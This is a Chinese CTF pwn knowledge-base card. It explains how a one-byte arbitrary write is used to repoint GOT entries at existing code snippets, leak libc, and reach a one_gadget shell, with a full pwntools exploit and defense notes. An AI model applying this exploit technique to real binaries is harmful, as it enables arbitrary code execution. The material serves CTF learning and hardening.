---
id: binary-pwn-stack-byte-write-got-code-snippet-loop-libc-leak-onegadget
title: '单字节任意写只覆盖 GOT 条目低 2 字节、直接指向程序内现成代码片段：memset@got→`call you_play` 变无限循环写，open@got→printf("flag: %s", buf) 片段泄 libc，exit@got→one_gadget，再改 check 变量在输/赢分支间切换取 shell'
type: scenario
domain: binary
path: binary/pwn
technique: byte-write-got-to-binary-code-snippet-loop-leak-onegadget
tags:
- pwn
- i386
- partial-relro
- lazy-binding
- got-overwrite
- byte-write
- code-reuse
- libc-leak
- onegadget
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-18'
updated: '2026-12-18'
verification:
  verified_by: V1382
  verified_at: '2026-12-18T22:43:12+08:00'
  notes: 已对照原文与截图(图21-25)核对：memset@got 0x804B034→0x08048bd5(call you_play) 无限循环、open@got 0x804B02C→0x08048cb4(printf flag 片段)、exit@got→call you_play、check 变量 0x0804B04D 写 -1 切分支、0x1462e/0x3AC69 one_gadget、open@got→0x08048cf2 等均与原文 exp 一致；PoC 为等价整理，未复跑。
url: /docs/binary/pwn/binary-pwn-stack-byte-write-got-code-snippet-loop-libc-leak-onegadget/
draft: false
kb_aliases:
- 单字节写 GOT 指向程序内 call 片段
- GOT 覆盖成 call you_play 无限循环
- open@got printf 泄 libc 片段
- exit@got one_gadget
- 改 check 变量切分支 getshell
- byte write got code snippet loop onegadget
---

## 一句话结论

仍是「输入当数组下标」的任意 1 字节写（`*(v1 + 0x804B056) = X`），但 GOT 条目在未解析时存的是 PLT 桩（高 2 字节已是 0x0804），所以只覆盖低 2 字节就能把任意 GOT 函数改指到**程序 text 里现成的代码片段**：`memset@got` 低 2 字节改成 `0x8bd5`（`0x08048bd5: call you_play`）→ main 末尾 `memset(...)` 重新进 you_play，把 9 次写变成无限次写；再 `open@got` 改成 `0x08048cb4`（赢分支里 `printf("Here is your flag: %s\n", buf)` 的起址）打印 buf 泄 libc 指针 → 算 one_gadget；`exit@got` 改成 `0x08048bd5`（call you_play）继续循环；之后 `exit@got` 换成 one_gadget、`open@got` 换成 `call _exit`，并通过写 check 关键变量（0x0804B04D）为 −1 / 非 −1 在「赢/输」两个 if 分支间切换来执行这些调用 → one_gadget。

## 原理

- **任意 1 字节写**：`v1 = input_num(); if (v1 == 9) { read(0, &buf, 4); X = buf; play(); } else { *(v1 + 0x804B056) = char X; ... }`。`v1` 可为负 → 写地址 `0x804B056 + v1`；写的内容 `X` 默认 `'X'`，可用输入 9 的 4 字节读改掉。for 循环最多 9 轮（玩家/AI 交替，`player` 每轮取反）→ 每轮 1 次字节写；`if (sub_80486F0(v1)) *(v1 + 0x804B04D) = -1;` 在特定条件下把 0x0804B04D 写 −1（也是可用的写原语之一）。
- **只改低 2 字节就够**：No PIE、Partial RELRO、lazy binding 的程序中，`memset/open/exit` 的 GOT 槽在首次调用前存的是 PLT 里的「push reloc_arg; jmp plt0」桩（0x08048xxx）。向 GOT 槽低 2 字节写 `0x8bd5` 等值，就把该函数改指到 text 里的目标地址；高 2 位（0x0804）不用动。
- **无限循环写**：程序在 for 循环之后（main 末尾）会调 `memset(...)`。把 `memset@got`（0x804B034）改成 `0x08048bd5`——那是 main 里一条 `call you_play` 指令的地址；`memset(...)` 一执行就跳回 `you_play` 再次接受输入 → 「单局 9 次写」变成可反复的无限次字节写。
- **泄 libc 的现成片段**：`open@got`（0x804B02C）改成 `0x08048cb4`——赢分支里 `printf("Here is your flag: %s\n", buf)` 这句的地址。当程序走到「赢」分支里的 `open("flag_simple", 0)` 时会调 open@plt → 实际跳到 `printf("Here is your flag: %s", buf)`，把 `buf` 当字符串打印出来（原 exp `ru("Here is your flag: "); leak=u32(p.recv(4))`）→ 泄 `buf` 里的 libc 指针（原 exp 量得 0xf7xxxf12 到 `__libc_start_main` 的偏移 0x1462e）。
- **控制分支**：`check` 关键变量在 0x0804B04D（原 exp 3 字节写 0xff → 0xffffffff = −1）。分支条件 `v1 == -1` → 赢分支（`puts("You win. Inconceivable!")`、`open(...)`、`printf`、`exit(0)`）；`v1 == 1` → 输分支。写 3 字节 0xff 进 −1 就进赢分支；把其中 1 字节改回 0x01 就不等于 −1 走输分支。
- **one_gadget**：泄出 libc 后 `onegadget = libc_base + 0x3AC69`（原 exp 值，随 libc 版本/远程不同）。
- **重入循环再切换**：`exit@got`（0x804B028）改成 `0x08048bd5`（call you_play）→ 赢分支末尾 `exit(0)` 又回到 you_play；此时继续写：把 `open@got` 改成 `0x08048cf2`（`call _exit` 的地址，跳过读 flag）与把 `exit@got` 改成 one_gadget，再把 check 改回 −1 → 走赢分支，open 调用变 `call _exit`（无副作用跳过），最后 `exit(0)` 经被改的 exit@got 跳到 one_gadget。
- **解题要点**：利用「单字节写 + GOT 低 2 字节 → 程序已有代码片段」把程序的控制流接成一条“循环 + 打印 + 跳转”的可复用链，无需完整 ROP。

## 触发条件

- Partial RELRO + lazy binding + No PIE：GOT 条目首次调用前存 0x0804xxxx 的 PLT 桩，写低 2 字节即可改指 text 内任意同段地址。
- 任意 1 字节写（或「下标+值」型写）：本例负下标写法每局最多 9 次；存在把单局循环延长的尾调用（如 main 末尾的 `memset`），可改成 `call stmt` 重入。
- 二进制 text 中存在所需的现成片段：`call you_play`（或等价可重入调用）、`printf(..., buf)` 之类的泄漏片段、`call _exit` 之类的跳过片段；地址已知（No PIE）。
- 关键分支条件变量地址固定且可写（如 0x0804B04D 的 check 变量），能把程序引到调用 open/exit 的分支。
- 有 libc 可泄并可算 one_gadget（或可 system）。

## 利用步骤

1. 第一次 you_play：用 `9 + 1 字节` 设 flavor 字节为 `0xd5`，再送 `offset = 0x804B034 − 0x804B056` 写 `memset@got` 低字节；第二次写 `0x8b` 到 `0x804B034+1` → `memset@got = 0x08048bd5`（`call you_play`）→ 循环无限化。
2. 给 `open@got` 0x804B02C 写 `\xb4\x8c` → 0x08048cb4（`printf("Here is your flag: %s\n", buf)` 片段）。
3. 给 `exit@got` 0x804B028 写 `\xd5\x8b` → 0x08048bd5（`call you_play`，循环）。
4. 给 check 关键变量 0x0804B04D 连续写 3 个 `\xff` → v1 = −1（赢分支）。
5. 收到 `Here is your flag: ` 后用 `u32(recv(4))` 得 `libc_leak`；`__libc_start_main = leak + 0x1462e`；`libc_base = __libc_start_main − libc.sym['__libc_start_main']`；`one = libc_base + 0x3AC69`。
6. `change(check+1, "\x01")` 使 v1 ≠ −1（输分支）→ 执行到再回到 you_play。
7. 给 `open@got` 写 `\xf2\x8c` → 0x08048cf2（`call _exit`）；给 `exit@got` 4 字节写 one_gadget 地址（分 4 次 `change`）。
8. 再 `change(check+1, "\xff")`（把 v1 打回 −1）→ 进赢分支：`open(...)` 实际 `call _exit` 跳过、最后 `exit(0)` 跳到 one_gadget → shell。

## PoC

```python
from pwn import *
context(arch='i386', os='linux')
p = process('./chall')                    # 原题远程地址略
libc = ELF('./libc-2.23.so.i386')

def change(addr, value):
    offset = addr - 0x804B056
    p.recvuntil(b"\nInput move (9 to change flavor): "); p.sendline(b"9"); p.send(value)
    p.recvuntil(b"\nInput move (9 to change flavor): "); p.sendline(str(offset).encode())

memset_got = 0x0804B034
open_got   = 0x0804B02C
exit_got   = 0x0804B028
check_var  = 0x0804B04D

p.recvuntil(b"Play (1)st or (2)nd? "); p.sendline(b"1")

change(memset_got, b'\xd5'); change(memset_got + 1, b'\x8b')     # memset@got -> call you_play
change(open_got, b'\xb4');   change(open_got + 1, b'\x8c')       # open@got -> printf flag 片段
change(exit_got, b'\xd5');   change(exit_got + 1, b'\x8b')       # exit@got -> call you_play
change(check_var, b'\xff'); change(check_var + 1, b'\xff'); change(check_var + 2, b'\xff')   # v1 = -1 -> 赢分支

p.recvuntil(b"Here is your flag: "); leak = u32(p.recv(4))
libc_start_main = leak + 0x1462e
libc_base = libc_start_main - libc.sym['__libc_start_main']
one = libc_base + 0x3AC69

change(check_var + 1, b'\x01')                                    # v1 != -1 -> 输分支
change(open_got, b'\xf2'); change(open_got + 1, b'\x8c')          # open@got -> call _exit
for i, b in enumerate(p32(one)): change(exit_got + i, bytes([b])) # exit@got -> one_gadget
change(check_var + 1, b'\xff')                                    # v1 = -1 -> 赢分支 -> exit(0)->one_gadget

p.interactive()
```

说明：GOT/check 的地址、`0x1462e`、`0x3AC69` 为原 exp 实测值（不同 libc 版本 one_gadget 不同）；`change` 的 `send(value)` 后接 `sendline(str(offset))` 是按原 exp 的 `sd` 写法；`check_var` 的 3 字节 `\xff` 令 v1 = 0xffffffff。原 exp 在泄漏步前有 `time.sleep(1)`/flush 以等输出。

## 变体与关联

- **单字节任意写 / lazy binding 相关**：[[binary-pwn-single-byte-arbitrary-write-lazy-binding-dt-debug-fsop]]、[[binary-pwn-single-byte-code-patch-leave-to-push-rcx-loop]]、[[binary-pwn-setuid-got-plt-lazy-binding-hijack]]。
- **改 DT_STRTAB 的另一种用法**（同源原语的另一条路线，见本批次另一卡）：`binary-pwn-stack-byte-write-dt-strtab-fake-strtab-memset-system`。
- **one_gadget 落点**：[[binary-pwn-rop-one-gadget-constraint-stack-register-setup]]、[[binary-pwn-heap-exit-hook-onegadget-negative-size-arbitrary-write]]。
- **变体**：如果不改 GOT 而能写 8 字节，直接 GOT→system；若 `exit@got`/`open@got` 已解析（高 2 字节非 0x0804）则「低 2 字节改到 text」不成立，需回退到完整地址写。
- **边界**：Full RELRO / BIND_NOW 会锁死 GOT；PIE 下片段地址未知；check 变量不可写则切不了分支。

## 检测与防御

- **构建**：Full RELRO + BIND_NOW（GOT 只读、启动即解析）；PIE。
- **代码**：下标做上下界（含负数）校验；避免把关键分支变量放在可被越界写碰到的静态区；`input_num` 的返回值不能直接当地址偏移。
- **审计/检测**：查 `*(v1 + K) = X` 型「输入作下标」写入；GOT 低 2 字节被改成 text 内地址（指向 `call` 指令）是典型迹象，可下断/告警；监控对 .got.plt 页的写入。
